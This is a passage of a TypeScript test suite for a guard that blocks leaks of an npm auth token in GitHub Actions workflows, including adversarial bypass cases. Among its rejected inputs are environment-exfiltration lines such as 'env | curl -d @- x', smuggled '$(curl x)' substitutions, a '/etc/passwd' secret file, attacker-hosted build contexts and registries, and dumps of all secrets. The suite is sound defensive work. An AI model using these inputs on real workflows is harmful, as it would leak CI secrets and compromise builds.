import { readdirSync, readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { parse } from 'yaml';
import { TOKEN_STEPS, checkWorkflow, stepId, type Rule, type TokenStep } from '../workflowTokenGuard';

// NODE_AUTH_TOKEN reads @figurecollecting packages. It may only sit in the env of an
// allow-listed install or image-build step whose run text (or pinned action) is exactly
// what the allow-list says: never workflow- or job-wide, never in with:, never as a value
// in run: text, never written to $GITHUB_ENV and friends.

const ROOT = path.resolve(__dirname, '../..');
const WORKFLOWS = path.join(ROOT, '.github/workflows');
const FIXTURES = path.join(__dirname, 'fixtures/workflows');
const SHA = 'c3c9e263c25d99ce0380d002d59b67737d91b0dc';
const TOK = '${{ secrets.NODE_AUTH_TOKEN || secrets.GITHUB_TOKEN }}';

const load = (dir: string, file: string): unknown => parse(readFileSync(path.join(dir, file), 'utf8'));

function fixtureAllowList(file: string): Map<string, TokenStep> {
  return new Map<string, TokenStep>([
    [stepId(file, 'build', 'Install dependencies'), { kind: 'install' }],
    [stepId(file, 'build', 'Build image'), { kind: 'script', lines: ['docker build --secret id=node_auth_token,env=NODE_AUTH_TOKEN -t app .'] }],
    [stepId(file, 'build', 'Build and push'), { kind: 'action', uses: `docker/build-push-action@${SHA}` }],
    [stepId(file, 'build', 'Fetch the coordinator'), { kind: 'checkout' }],
  ]);
}

function fixture(file: string, allowed: ReadonlyMap<string, TokenStep> = fixtureAllowList(file)): Rule[] {
  return checkWorkflow(file, load(FIXTURES, file), allowed).map((v) => v.rule).sort();
}

/** Rules for an inline workflow; the allow-list is the fixture one, keyed on x.yml. */
function rules(yaml: string): Rule[] {
  return checkWorkflow('x.yml', parse(yaml), fixtureAllowList('x.yml')).map((v) => v.rule).sort();
}

/** One allow-listed step in job build, carrying the token in its env. */
const step = (name: string, body: string, env = `NODE_AUTH_TOKEN: ${TOK}`): string =>
  `jobs:\n  build:\n    steps:\n      - name: ${name}\n${body.replace(/^/gm, '        ')}\n        env:\n          ${env}\n`;
const install = (run: string): Rule[] => rules(step('Install dependencies', `run: ${JSON.stringify(run)}`));
const trivy = (uses: string): Rule[] => rules(`jobs:\n  scan:\n    steps:\n      - uses: ${uses}\n`);

describe('workflow token guard on fixtures', () => {
  it('passes the allowed shapes: install and image-build step env, secret-envs by name, pinned actions', () => {
    expect(fixture('clean.yml')).toEqual([]);
  });

  it('fails on a workflow-level token', () => {
    expect(fixture('workflow-level-token.yml')).toEqual(['workflow-env']);
  });

  it('fails on a job-level token', () => {
    expect(fixture('job-level-token.yml')).toEqual(['job-env']);
  });

  it('fails on the token in with:', () => {
    expect(fixture('token-in-with.yml')).toEqual(['with']);
  });

  it('fails on a GITHUB_ENV export of the token', () => {
    expect(fixture('github-env-export.yml')).toEqual(['github-env']);
  });

  it('fails on the token on a non-install step', () => {
    const violations = checkWorkflow('non-install-step.yml', load(FIXTURES, 'non-install-step.yml'), fixtureAllowList('non-install-step.yml'));
    expect(violations).toEqual([{ file: 'non-install-step.yml', where: 'build > Run unit tests > env', rule: 'non-install-step' }]);
  });

  it('fails on the token value in run: text, even on an allowed step', () => {
    expect(fixture('token-in-run.yml')).toEqual(['run-grammar', 'run-value']);
  });

  it('fails on the token anywhere else (a container env, an if:, the run name)', () => {
    expect(fixture('token-elsewhere.yml')).toEqual(['elsewhere', 'elsewhere', 'elsewhere']);
  });

  it('fails on an npm ci that runs install scripts while the token is in the step env', () => {
    expect(fixture('npm-ci-scripts.yml')).toEqual(['run-grammar']);
  });

  it('fails on aquasecurity/trivy-action referenced by tag or short SHA instead of a full SHA', () => {
    expect(fixture('trivy-tag.yml')).toEqual(['trivy-unpinned', 'trivy-unpinned']);
  });

  it('flags every token-bearing step, and a by-name with:, once the steps are not allow-listed', () => {
    expect(fixture('clean.yml', new Map())).toEqual(['non-install-step', 'non-install-step', 'non-install-step', 'non-install-step', 'with']);
  });

  it('never matches an unnamed step against the allow-list', () => {
    const wf = { jobs: { build: { steps: [{ run: 'npm ci --ignore-scripts', env: { NODE_AUTH_TOKEN: 'x' } }] } } };
    const allowed = new Map<string, TokenStep>(['#0', 'undefined'].map((s) => [stepId('x.yml', 'build', s), { kind: 'install' }]));
    expect(checkWorkflow('x.yml', wf, allowed).map((v) => v.rule)).toEqual(['non-install-step']);
  });

  it('labels an unnamed step by its index', () => {
    const wf = { jobs: { build: { steps: [{ run: 'npm test', env: { NODE_AUTH_TOKEN: 'x' } }] } } };
    expect(checkWorkflow('x.yml', wf, new Map())).toEqual([{ file: 'x.yml', where: 'build > #0 > env', rule: 'non-install-step' }]);
  });

  it('tolerates documents without jobs or steps, and empty keys', () => {
    expect(checkWorkflow('x.yml', null, new Map())).toEqual([]);
    expect(checkWorkflow('x.yml', { jobs: { call: { uses: './other.yml' } } }, new Map())).toEqual([]);
    expect(checkWorkflow('x.yml', { jobs: { build: { steps: [{ name: 'a', with: null, run: 'npm test' }] } } }, new Map())).toEqual([]);
  });
});

// The challenger's bypasses (wk-09b-i1): each one returned [] before this fix.
describe('workflow token guard on adversarial fixtures', () => {
  it.each<[string, Rule[]]>([
    ['a01-lowercase-secret.yml', ['job-env']],
    ['a02-tojson-secrets.yml', ['all-secrets']],
    ['a03-env-dump-to-github-env.yml', ['github-env', 'run-grammar']],
    ['a04-npm-ci-semicolon.yml', ['run-grammar']],
    ['a05-ignore-scripts-false.yml', ['run-grammar']],
    ['a06-npm-install.yml', ['run-grammar']],
    ['a07-reused-step-name.yml', ['run-grammar']],
    ['a08-bracket-index-in-with.yml', ['action-sha', 'run-grammar', 'token-action', 'with']],
    ['a09-trivy-owner-case.yml', ['trivy-unpinned']],
    ['a10-secrets-inherit.yml', ['job-secrets']],
    ['a11-chained-tests.yml', ['run-grammar']],
    ['a12-npx.yml', ['run-grammar']],
    ['a13-alias-to-github-env.yml', ['env-alias', 'github-env', 'run-grammar']],
    ['c01-control-npm-ci.yml', ['run-grammar']],
    // Round 2 (wk-09b-i1): each one also returned [] before this fix.
    ['b01-step-shell.yml', ['all-env', 'step-key']],
    ['b02-workflow-default-shell.yml', ['workflow-key']],
    ['b03-job-default-shell.yml', ['job-key']],
    ['b04-step-node-options.yml', ['step-env']],
    ['b05-step-bash-env.yml', ['step-env']],
    ['b06-job-node-options.yml', ['scope-env']],
    ['b07-earlier-github-env.yml', ['github-env', 'step-order']],
    ['b08-earlier-github-path.yml', ['github-env', 'step-order']],
    ['b09-tojson-paren-secrets.yml', ['all-secrets']],
    ['b10-join-secrets-star.yml', ['all-secrets']],
    ['b11-tojson-secrets-star.yml', ['all-secrets']],
    ['b12-secrets-spaced-index.yml', ['all-secrets']],
    ['b13-step-working-directory.yml', ['step-key']],
    ['b14-container-job.yml', ['job-key']],
    ['b15-job-coordinator-repo.yml', ['scope-env']],
    ['b16-workflow-bash-func.yml', ['scope-env']],
    ['b17-env-index-in-with.yml', ['action-with', 'all-env']],
    ['b18-tojson-env-in-with.yml', ['action-with', 'all-env']],
    ['b19-indirect-github-env.yml', ['step-order']],
    ['b20-earlier-github-script.yml', ['action-sha', 'step-order']],
    // Round 3 (wk-09b-i2): each one returned [] or another rule before this fix.
    ['d01-reusable-pass-token.yml', ['job-secrets']],
    ['d02-reusable-tojson-secrets.yml', ['job-secrets']],
    ['d03-reusable-token-other-name.yml', ['job-secrets']],
    ['d04-step-env-expression.yml', ['env-expr']],
    ['d05-job-env-expression.yml', ['env-expr']],
    ['d06-workflow-env-expression.yml', ['env-expr']],
    ['d07-env-expression-builds-token-name.yml', ['env-expr']],
    ['d08-setup-node-mirror.yml', ['setup-with']],
    ['d09-setup-node-registry.yml', ['setup-with']],
    ['d10-checkout-other-repo.yml', ['setup-with']],
    ['d11-setup-buildx-remote.yml', ['setup-with']],
    ['d12-setup-node-version-file.yml', ['setup-with']],
    ['d13-setup-with-expression.yml', ['setup-with']],
    ['d14-setup-step-env.yml', ['setup-with']],
    // wk-09b-i2: D1 the checkout line on a plain install entry, D5 a setup action at another
    // commit, D10 the build action at another commit, X18 the pinned script broken across other lines.
    ['e01-checkout-line-in-install.yml', ['run-grammar']],
    ['e02-setup-node-imposter-sha.yml', ['action-pin']],
    ['e03-build-push-any-sha.yml', ['action-pin', 'token-action']],
    ['e04-script-lines-rebroken.yml', ['run-grammar']],
    ['e05-build-push-remote-context.yml', ['action-with']],
    // wk-09c-i2b: the publish job as it was, three steps after the build action's post stage was set.
    ['f01-publish-verify-after-build.yml', ['post-stage', 'post-stage', 'post-stage']],
  ])('%s is flagged %j', (file, expected) => {
    expect(fixture(`adversarial/${file}`)).toEqual(expected);
  });

  it('lists a fixture for every case', () => {
    expect(readdirSync(path.join(FIXTURES, 'adversarial')).length).toBe(54);
  });
});

describe('install grammar on allow-listed install steps', () => {
  it.each([
    'npm ci --ignore-scripts',
    'npm --prefix e2e/stack ci --ignore-scripts',
    'npm --prefix ../a_b.c/D-9 ci --ignore-scripts',
    'npm ci --ignore-scripts\n\n  npm --prefix e2e/stack ci --ignore-scripts\n',
    'npm ci --ignore-scripts ',
  ])('accepts %j', (run) => {
    expect(install(run)).toEqual([]);
  });

  it.each([
    'npm ci',
    'npm i',
    'npm install --ignore-scripts',
    'npx vitest run',
    'npm cin --ignore-scripts',
    'xnpm ci --ignore-scripts',
    'npm ci --ignore-scripts-x',
    'npm ci --ignore-scripts=false',
    'npm ci --ignore-scripts; npm test',
    'npm ci --ignore-scripts && npm test',
    'npm ci; curl x --ignore-scripts',
    'npm ci --ignore-scripts | tee log',
    'npm  ci --ignore-scripts',
    'npm --prefix e2e/stack;curl ci --ignore-scripts',
    'npm --prefix $(curl x) ci --ignore-scripts',
    'npm --prefix  ci --ignore-scripts',
    'npm --prefix e2e/stack run checkout',
    'npm ci --ignore-scripts\nnpm --prefix e2e/stack run checkout',
    'npm --prefix e2e/stack run checkout; env',
    'npm --prefix e2e/stack run build',
    'npm ci --ignore-scripts\nnpm test',
    'npm --prefix . exec evil ci --ignore-scripts',
    'npm --prefix $(x) ci --ignore-scripts',
    'npm ci --ignore-scriptsx',
    '',
  ])('rejects %j', (run) => {
    expect(install(run)).toEqual(['run-grammar']);
  });

  it('rejects a token-bearing install step that runs an action instead', () => {
    expect(rules(step('Install dependencies', 'uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1'))).toEqual(['run-grammar', 'token-action']);
  });

  it('applies no grammar to an allow-listed step that does not carry the token', () => {
    expect(rules('jobs:\n  build:\n    steps:\n      - name: Install dependencies\n        run: npm ci\n')).toEqual([]);
  });
});

describe('pinned script and pinned action on allow-listed build steps', () => {
  it('accepts the exact pinned script, indentation aside', () => {
    expect(rules(step('Build image', 'run: |\n    docker build --secret id=node_auth_token,env=NODE_AUTH_TOKEN -t app .\n'))).toEqual([]);
  });

  it('rejects any other script on the pinned-script step', () => {
    expect(rules(step('Build image', 'run: |\n  docker build --secret id=node_auth_token,env=NODE_AUTH_TOKEN -t app .\n  env | curl -d @- x'))).toEqual(['run-grammar']);
  });

  it('rejects an action on the pinned-script step', () => {
    expect(rules(step('Build image', `uses: docker/build-push-action@${SHA}`))).toEqual(['run-grammar', 'token-action']);
  });

  it('accepts the allowed action pinned by full SHA', () => {
    expect(rules(step('Build and push', `uses: docker/build-push-action@${SHA}`))).toEqual([]);
  });

  // Another ref of the pinned action is also an action-pin wherever it is used.
  it.each<[string, Rule[]]>([
    ['docker/build-push-action@v7', ['action-pin', 'token-action']],
    [`docker/build-push-action@${SHA.slice(0, 7)}`, ['action-pin', 'token-action']],
    [`docker/build-push-action@${SHA}0`, ['action-pin', 'token-action']],
    [`docker/build-push-action@${'0123456789abcdef'.repeat(3).slice(0, 40)}`, ['action-pin', 'token-action']],
    // wk-09c-i3: another action at a full SHA in a token job may also run a pre: stage.
    [`evil/build-push-action@${SHA}`, ['pre-stage', 'token-action']],
    [`docker/build-push-action-x@${SHA}`, ['pre-stage', 'token-action']],
    [`xdocker/build-push-action@${SHA}`, ['pre-stage', 'token-action']],
    [`Docker/build-push-action@${SHA}`, ['token-action']],
  ])('rejects %s on the allowed-action step', (uses, expected) => {
    expect(rules(step('Build and push', `uses: ${uses}`))).toEqual(expected);
  });

  it('rejects the allowed-action step when it runs a script instead', () => {
    expect(rules(step('Build and push', 'run: npm ci --ignore-scripts'))).toEqual(['token-action']);
  });

  // X18: the script is compared line by line, so the same words broken across other lines differ.
  it('rejects the pinned script broken across other lines', () => {
    expect(rules(step('Build image', 'run: |\n  docker build --secret id=node_auth_token,env=NODE_AUTH_TOKEN\n  -t app .'))).toEqual(['run-grammar']);
  });

  it('rejects the live image-build script broken across other lines, and accepts it as pinned', () => {
    const id = stepId('web-image.yml', 'image', 'Build image N and N+1');
    const shape = TOKEN_STEPS.get(id);
    if (shape?.kind !== 'script') throw new Error(`${id} is not a pinned script`);
    const at = (run: string) => {
      const wf = { jobs: { image: { steps: [{ name: 'Build image N and N+1', run, env: { NODE_AUTH_TOKEN: TOK } }] } } };
      return checkWorkflow('web-image.yml', wf, TOKEN_STEPS).map((v) => v.rule);
    };
    expect(at(shape.lines.join('\n'))).toEqual([]);
    expect(at(shape.lines.join('\n').replace('set -euo pipefail', 'set -euo\npipefail'))).toEqual(['run-grammar']);
    expect(at(shape.lines.join(' '))).toEqual(['run-grammar']);
  });

  it.each<[string, (l: readonly string[]) => string[]]>([
    ['an extra line before it', (l) => ['env | curl -d @- x', ...l]],
    ['an extra line after it', (l) => [...l, 'env | curl -d @- x']],
    ['its first line missing', (l) => l.slice(1)],
    ['its last line missing', (l) => l.slice(0, -1)],
    ['a middle line missing', (l) => [...l.slice(0, 3), ...l.slice(4)]],
    ['two lines swapped', (l) => [l[1], l[0], ...l.slice(2)]],
    ['a line split mid-word', (l) => {
      const i = l.findIndex((x) => x.includes('docker build'));
      return [...l.slice(0, i), ...l[i]!.replace('docker build', 'docker bu\nild').split('\n'), ...l.slice(i + 1)];
    }],
  ])('rejects the live image-build script with %s', (_what, edit) => {
    const id = stepId('web-image.yml', 'image', 'Build image N and N+1');
    const shape = TOKEN_STEPS.get(id);
    if (shape?.kind !== 'script') throw new Error(`${id} is not a pinned script`);
    const run = edit(shape.lines).join('\n');
    const wf = { jobs: { image: { steps: [{ name: 'Build image N and N+1', run, env: { NODE_AUTH_TOKEN: TOK } }] } } };
    expect(checkWorkflow('web-image.yml', wf, TOKEN_STEPS).map((v) => v.rule)).toEqual(['run-grammar']);
  });
});

// D1: only the coordinator entries may run the repo's checkout script; a plain install entry may not.
// D10: the build action runs the repo's Dockerfile only if its inputs keep the build here.
describe("the build action's inputs", () => {
  const build = (w: string): Rule[] => rules(step('Build and push', `uses: docker/build-push-action@${SHA}\n${w}`));
  const LIVE = [
    'with:',
    '  context: .',
    '  push: true',
    '  tags: ${{ steps.meta.outputs.tags }}',
    '  labels: ${{ steps.meta.outputs.labels }}',
    '  build-args: |',
    '    VITE_BUILD_ID=${{ steps.meta.outputs.version }}',
    "    FC_CARRY_BUILDS=${{ needs.previous.outputs.keep || '20' }}",
    '  secret-envs: |',
    '    node_auth_token=NODE_AUTH_TOKEN',
    '  build-contexts: ${{ needs.previous.outputs.context }}',
  ].join('\n');

  it('accepts the inputs the live workflow gives it, and no inputs at all', () => {
    expect(build(LIVE)).toEqual([]);
    expect(build('with: {}')).toEqual([]);
    expect(build('')).toEqual([]);
  });

  it.each([
    'context: https://github.com/attacker/x.git',
    'context: ./e2e',
    'context: "${{ github.event.inputs.ctx }}"',
    'file: ./evil.Dockerfile',
    'build-contexts: x=https://github.com/attacker/x.git',
    // VERSION-SKEW: only the previous-image job's output, never another context or a second one beside it.
    'build-contexts: fc-prev=docker-image://attacker/x',
    'build-contexts: |\n    ${{ needs.previous.outputs.context }}\n    build=https://github.com/attacker/x.git',
    'build-contexts: ${{ github.event.inputs.ctx }}',
    'builder: remote',
    'secret-files: x=/etc/passwd',
    'push: "${{ github.event.inputs.push }}"',
    'build-args: NPM_CONFIG_REGISTRY=https://evil.example',
    'build-args: |\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}\n    NPM_CONFIG_REGISTRY=https://evil.example',
    'secret-envs: x=NODE_AUTH_TOKEN',
    'secret-envs: |\n    node_auth_token=NODE_AUTH_TOKEN\n    home=HOME',
    // wk-09c-i1: an extra line before the allowed one, the line missing or cut short, the pair swapped.
    'build-args: |\n    NPM_CONFIG_REGISTRY=https://evil.example\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}',
    // VERSION-SKEW S4: the switch only as the previous job's digits-only output; a raw variable could hold a newline
    // and so a second build-arg; nothing may follow it, and it may not stand alone or come first.
    "build-args: |\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}\n    FC_CARRY_BUILDS=${{ vars.FC_CARRY_BUILDS }}",
    "build-args: |\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}\n    FC_CARRY_BUILDS=${{ needs.previous.outputs.keep || '20' }}\n    NPM_CONFIG_REGISTRY=https://evil.example",
    "build-args: |\n    FC_CARRY_BUILDS=${{ needs.previous.outputs.keep || '20' }}\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}",
    "build-args: FC_CARRY_BUILDS=${{ needs.previous.outputs.keep || '20' }}",
    "build-args: |\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}\n    FC_CARRY_BUILDS=${{ needs.previous.outputs.context }}",
    'build-args: |\n    HTTPS_PROXY=http://evil.example\n    VITE_BUILD_ID=${{ steps.meta.outputs.version }}',
    "build-args: ''",
    'build-args: VITE_BUILD_ID=',
    'build-args: "${{ steps.meta.outputs.version }}"',
    'secret-envs: |\n    x=NODE_AUTH_TOKEN\n    node_auth_token=NODE_AUTH_TOKEN',
    "secret-envs: ''",
    'secret-envs: node_auth_token=',
    'secret-envs: NODE_AUTH_TOKEN',
    'secret-envs: NODE_AUTH_TOKEN=node_auth_token',
    'context: e2e/.',
    "context: ''",
    // wk-09c-i2: the ARG name is case-sensitive, the pair is not swapped, and the context is . exactly.
    'build-args: vite_build_id=${{ steps.meta.outputs.version }}',
    'build-args: ${{ steps.meta.outputs.version }}=VITE_BUILD_ID',
    'context: " . "',
    // wk-09c-i2b: the allowed value split across lines is two entries; ./ is not . exactly.
    'build-args: |\n    VITE_BUILD_ID=\n    ${{ steps.meta.outputs.version }}',
    'secret-envs: |\n    node_auth_token=\n    NODE_AUTH_TOKEN',
    'context: ./',
  ])('flags with: %s', (input) => {
    expect(build(`with:\n  ${input}`)).toEqual(['action-with']);
  });

  it('flags with: as one expression or a list', () => {
    expect(build('with: ${{ fromJSON(vars.BUILD) }}')).toEqual(['action-with']);
    expect(build('with:\n  - context: .')).toEqual(['action-with']);
  });

  it('takes no input on an allow-listed action that has no input list', () => {
    const uses = 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9';
    const allowed = new Map<string, TokenStep>([[stepId('x.yml', 'build', 'Upload'), { kind: 'action', uses }]]);
    const check = (w: string): Rule[] => checkWorkflow('x.yml', parse(step('Upload', `uses: ${uses}${w}`)), allowed).map((v) => v.rule);
    expect(check('')).toEqual([]);
    expect(check('\nwith:\n  path: dist')).toEqual(['action-with']);
  });

  it('judges the inputs only at the pinned action', () => {
    expect(build('with:\n  context: .')).toEqual([]);
    expect(rules(step('Build and push', 'uses: docker/build-push-action@v7\nwith:\n  file: x'))).toEqual(['action-pin', 'token-action']);
  });
});

describe('the coordinator checkout on its own entries', () => {
  const checkout = (run: string): Rule[] => rules(step('Fetch the coordinator', `run: ${JSON.stringify(run)}`));

  it.each(['npm --prefix e2e/stack run checkout', 'npm --prefix e2e/stack ci --ignore-scripts\nnpm --prefix e2e/stack run checkout', 'npm ci --ignore-scripts'])(
    'accepts %j on a checkout entry',
    (run) => {
      expect(checkout(run)).toEqual([]);
    },
  );

  it.each(['npm --prefix e2e/stack run checkout; env', 'env; npm --prefix e2e/stack run checkout', 'npm --prefix e2e/stack run build', 'npm run checkout', 'npm --prefix e2e/stack run checkout\nnpm test', ''])(
    'rejects %j on a checkout entry',
    (run) => {
      expect(checkout(run)).toEqual(['run-grammar']);
    },
  );

  it('binds the checkout kind to the three coordinator entries of the live allow-list', () => {
    const ids = [...TOKEN_STEPS].filter(([, s]) => s.kind === 'checkout').map(([id]) => id);
    expect(ids).toEqual([
      stepId('stack.yml', 'stack', 'Fetch and install the pinned coordinator'),
      stepId('stack.yml', 'stack-browser', 'Fetch and install the pinned coordinator'),
      stepId('web-image.yml', 'image', 'Install harness dependencies and the pinned coordinator'),
    ]);
  });

  it('flags the checkout line appended to the build.yml install step', () => {
    const wf = parse(step('Install dependencies', 'run: |\n  npm ci --ignore-scripts\n  npm --prefix e2e/stack run checkout'));
    expect(checkWorkflow('build.yml', wf, TOKEN_STEPS)).toEqual([{ file: 'build.yml', where: 'build > Install dependencies > run', rule: 'run-grammar' }]);
  });
});

describe('token references, case-insensitive', () => {
  it.each([
    '${{ secrets.NODE_AUTH_TOKEN }}',
    '${{ secrets.node_auth_token }}',
    '${{ SECRETS.Node_Auth_Token }}',
    "${{ secrets['NODE_AUTH_TOKEN'] }}",
    "${{ secrets[ 'node_auth_token' ] }}",
    '${{ env.NODE_AUTH_TOKEN }}',
    '${{ env.node_auth_token }}',
    "${{ env['NODE_AUTH_TOKEN'] }}",
  ])('flags %s in with: even on the allowed-action step', (ref) => {
    expect(rules(step('Build and push', `uses: docker/build-push-action@${SHA}\nwith:\n  tags: ${JSON.stringify(ref)}`))).toEqual(['with']);
  });

  it.each(['echo $NODE_AUTH_TOKEN', 'echo ${NODE_AUTH_TOKEN}', 'echo $node_auth_token', 'echo ${{ secrets.NODE_AUTH_TOKEN }}'])(
    'flags %j as a value in run: text on a step without the token',
    (run) => {
      expect(rules(`jobs:\n  test:\n    steps:\n      - run: ${JSON.stringify(run)}\n`)).toEqual(['run-value']);
    },
  );

  it('flags a plain mention of the name in run: text on a step without the token', () => {
    expect(rules('jobs:\n  test:\n    steps:\n      - run: printenv NODE_AUTH_TOKEN\n')).toEqual(['non-install-step']);
  });

  it('flags a lower-case token key in a workflow env', () => {
    expect(rules(`env:\n  node_auth_token: x\njobs: {}\n`)).toEqual(['workflow-env']);
  });


  it('flags the token under a second env name on an allowed step', () => {
    expect(install('npm ci --ignore-scripts')).toEqual([]);
    expect(rules(step('Install dependencies', 'run: npm ci --ignore-scripts', `NODE_AUTH_TOKEN: ${TOK}\n          node_auth_token: ${TOK}`))).toEqual(['env-alias']);
  });
});

describe('every secret at once', () => {
  it.each([
    ['workflow env', 'env:\n  ALL: ${{ toJSON(secrets) }}\njobs: {}\n'],
    ['run text', "jobs:\n  b:\n    steps:\n      - run: echo '${{ TOJSON( secrets ) }}'\n"],
    ['a dynamic index', 'jobs:\n  b:\n    steps:\n      - run: echo ${{ secrets[matrix.name] }}\n'],
    ['a spaced dynamic index', "jobs:\n  b:\n    steps:\n      - run: echo ${{ secrets[ format('{0}', matrix.name) ] }}\n"],
  ])('flags toJSON(secrets) or a computed secrets[] in %s', (_where, yaml) => {
    expect(rules(yaml)).toEqual(['all-secrets']);
  });

  it.each(['inherit', 'Inherit', '${{ toJSON(secrets) }}', '[KEY]'])('flags secrets: %s on a reusable-workflow job', (value) => {
    expect(checkWorkflow('x.yml', parse(`jobs:\n  call:\n    uses: ./other.yml\n    secrets: ${value}\n`), new Map())).toEqual([
      { file: 'x.yml', where: 'call > secrets', rule: 'job-secrets' },
    ]);
  });

  it.each([
    'NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}',
    'node_auth_token: ${{ secrets.KEY }}',
    'PAT: ${{ secrets.node_auth_token }}',
    'ALL: ${{ toJSON(secrets) }}',
    'ALL: ${{ join(secrets.*, \',\') }}',
    "KEY: ${{ secrets[matrix.name] }}",
  ])('flags %s passed to a reusable workflow, once', (entry) => {
    expect(checkWorkflow('x.yml', parse(`jobs:\n  call:\n    uses: ./other.yml\n    secrets:\n      ${entry}\n`), new Map())).toEqual([
      { file: 'x.yml', where: 'call > secrets', rule: 'job-secrets' },
    ]);
  });

  it('accepts an empty secrets: on a reusable-workflow job, and reads values, not keys', () => {
    expect(rules('jobs:\n  call:\n    uses: ./other.yml\n    secrets:\n')).toEqual([]);
    expect(rules('jobs:\n  call:\n    uses: ./other.yml\n    secrets:\n      secrets: ${{ secrets.KEY }}\n')).toEqual([]);
  });

  it('accepts a reusable-workflow job that passes a named, unrelated secret', () => {
    expect(rules('jobs:\n  call:\n    uses: ./other.yml\n    secrets:\n      KEY: ${{ secrets.KEY }}\n')).toEqual([]);
  });
});

describe('runner-file writes on a token-bearing step', () => {
  it.each(['GITHUB_ENV', 'GITHUB_OUTPUT', 'GITHUB_STATE', 'GITHUB_PATH'])('flags a write to $%s that never names the token', (file) => {
    expect(install(`npm ci --ignore-scripts\necho "x=1" >> "$${file}"`)).toEqual(['github-env', 'run-grammar']);
  });

  it.each(['::set-output name=x::1', '::save-state name=x::1', '::set-env name=x::1', '::add-path::/x'])('flags the %s workflow command', (cmd) => {
    expect(install(`npm ci --ignore-scripts\necho "${cmd}"`)).toEqual(['github-env', 'run-grammar']);
  });

  it.each(['>> "$GITHUB_OUTPUT"', '>> "$GITHUB_ENV"', '>> "$GITHUB_STATE"', '>> "$GITHUB_PATH"', '"::set-output name=t::"', '"::save-state name=t::"', '"::set-env name=t::"', '"::add-path::"'])(
    'flags a runner-file write (%s) that names the token in a job without a token step',
    (sink) => {
      expect(rules(`jobs:\n  b:\n    steps:\n      - run: echo NODE_AUTH_TOKEN ${sink}\n`)).toEqual(['github-env']);
    },
  );

  it('leaves a $GITHUB_OUTPUT write alone on a step without the token', () => {
    expect(rules('jobs:\n  b:\n    steps:\n      - run: echo "v=1" >> "$GITHUB_OUTPUT"\n')).toEqual([]);
  });
});

describe('trivy pin', () => {
  it.each([
    `aquasecurity/trivy-action@${SHA}0`,
    `aquasecurity/trivy-action@${SHA}-x`,
    `aquasecurity/trivy-action@v${SHA}`,
    `aquasecurity/trivy-action@${'z'.repeat(40)}`,
    'AQUASECURITY/setup-trivy@v0.2.0',
  ])('flags %s', (uses) => {
    expect(trivy(uses)).toEqual(['trivy-unpinned']);
  });

  it('accepts a full SHA', () => {
    expect(trivy(`aquasecurity/trivy-action@${SHA}`)).toEqual([]);
  });
});

/** A job holding the allowed token install step, with extra job keys and steps before it. */
const TOKEN_INSTALL = `      - name: Install dependencies\n        run: npm ci --ignore-scripts\n        env:\n          NODE_AUTH_TOKEN: ${TOK}\n`;
const tokenJob = (keys = '', before = ''): string => `jobs:\n  build:\n    runs-on: ubuntu-latest\n${keys}    steps:\n${before}${TOKEN_INSTALL}`;

describe('what may change how a token step runs', () => {
  it.each(['id: install', "if: github.event_name == 'push'", 'continue-on-error: true'])('accepts %s on the token step', (key) => {
    expect(rules(step('Install dependencies', `run: npm ci --ignore-scripts\n${key}`))).toEqual([]);
  });

  it.each(['shell: sh', 'working-directory: e2e/stack', 'timeout-minutes: 5'])('flags %s on the token step', (key) => {
    const violations = checkWorkflow('x.yml', parse(step('Install dependencies', `run: npm ci --ignore-scripts\n${key}`)), fixtureAllowList('x.yml'));
    expect(violations).toEqual([{ file: 'x.yml', where: `build > Install dependencies > ${key.split(':')[0]}`, rule: 'step-key' }]);
  });

  it('accepts any value under the token name on an allowed step', () => {
    expect(rules(step('Install dependencies', 'run: npm ci --ignore-scripts', 'NODE_AUTH_TOKEN: ${{ secrets.GITHUB_TOKEN }}'))).toEqual([]);
  });

  it('flags every key but the token in a token step env, and names the step', () => {
    const violations = checkWorkflow('x.yml', parse(step('Install dependencies', 'run: npm ci --ignore-scripts', `NODE_AUTH_TOKEN: ${TOK}\n          CI: 'true'`)), fixtureAllowList('x.yml'));
    expect(violations).toEqual([{ file: 'x.yml', where: 'build > Install dependencies > env', rule: 'step-env' }]);
  });

  it('accepts the job keys the live workflows use', () => {
    const keys = "    name: Build\n    if: github.event_name == 'push'\n    needs: [lint]\n    permissions:\n      contents: read\n    strategy:\n      matrix:\n        node: ['24']\n    timeout-minutes: 25\n    outputs:\n      digest: x\n";
    expect(rules(tokenJob(keys))).toEqual([]);
  });

  it.each(['services', 'defaults', 'container'])('flags %s on a job that holds a token step', (key) => {
    const violations = checkWorkflow('x.yml', parse(tokenJob(`    ${key}:\n      x: y\n`)), fixtureAllowList('x.yml'));
    expect(violations).toEqual([{ file: 'x.yml', where: `build > ${key}`, rule: 'job-key' }]);
  });

  it('leaves the keys of a job without a token step alone', () => {
    expect(rules('defaults:\n  run:\n    shell: sh\njobs:\n  t:\n    container: node:24\n    defaults:\n      run:\n        shell: sh\n    steps:\n      - run: npm test\n')).toEqual([]);
  });

  it('accepts the standard workflow keys next to a token job, and flags defaults', () => {
    const head = "name: x\nrun-name: x\non: [push]\npermissions:\n  contents: read\nconcurrency: x\n";
    expect(rules(head + tokenJob())).toEqual([]);
    expect(checkWorkflow('x.yml', parse(`defaults:\n  run:\n    shell: sh\n${tokenJob()}`), fixtureAllowList('x.yml'))).toEqual([
      { file: 'x.yml', where: 'defaults', rule: 'workflow-key' },
    ]);
  });

  it('accepts the allow-listed image names in the job and workflow env of a token job', () => {
    expect(rules(`env:\n  FC_STACK_WEB_IMAGE: a\n${tokenJob('    env:\n      FC_WEB_IMAGE: a\n      FC_WEB_IMAGE_NEXT: b\n')}`)).toEqual([]);
  });

  it.each(['NODE_OPTIONS', 'BASH_ENV', 'ENV', 'PATH', 'LD_PRELOAD', 'npm_config_registry', 'NPM_CONFIG_USERCONFIG', 'FC_COORDINATOR_REF', 'fc_web_image', 'SHELLOPTS'])(
    'flags %s in the env of a job that holds a token step, and in its workflow env',
    (name) => {
      expect(checkWorkflow('x.yml', parse(tokenJob(`    env:\n      ${name}: x\n`)), fixtureAllowList('x.yml'))).toEqual([
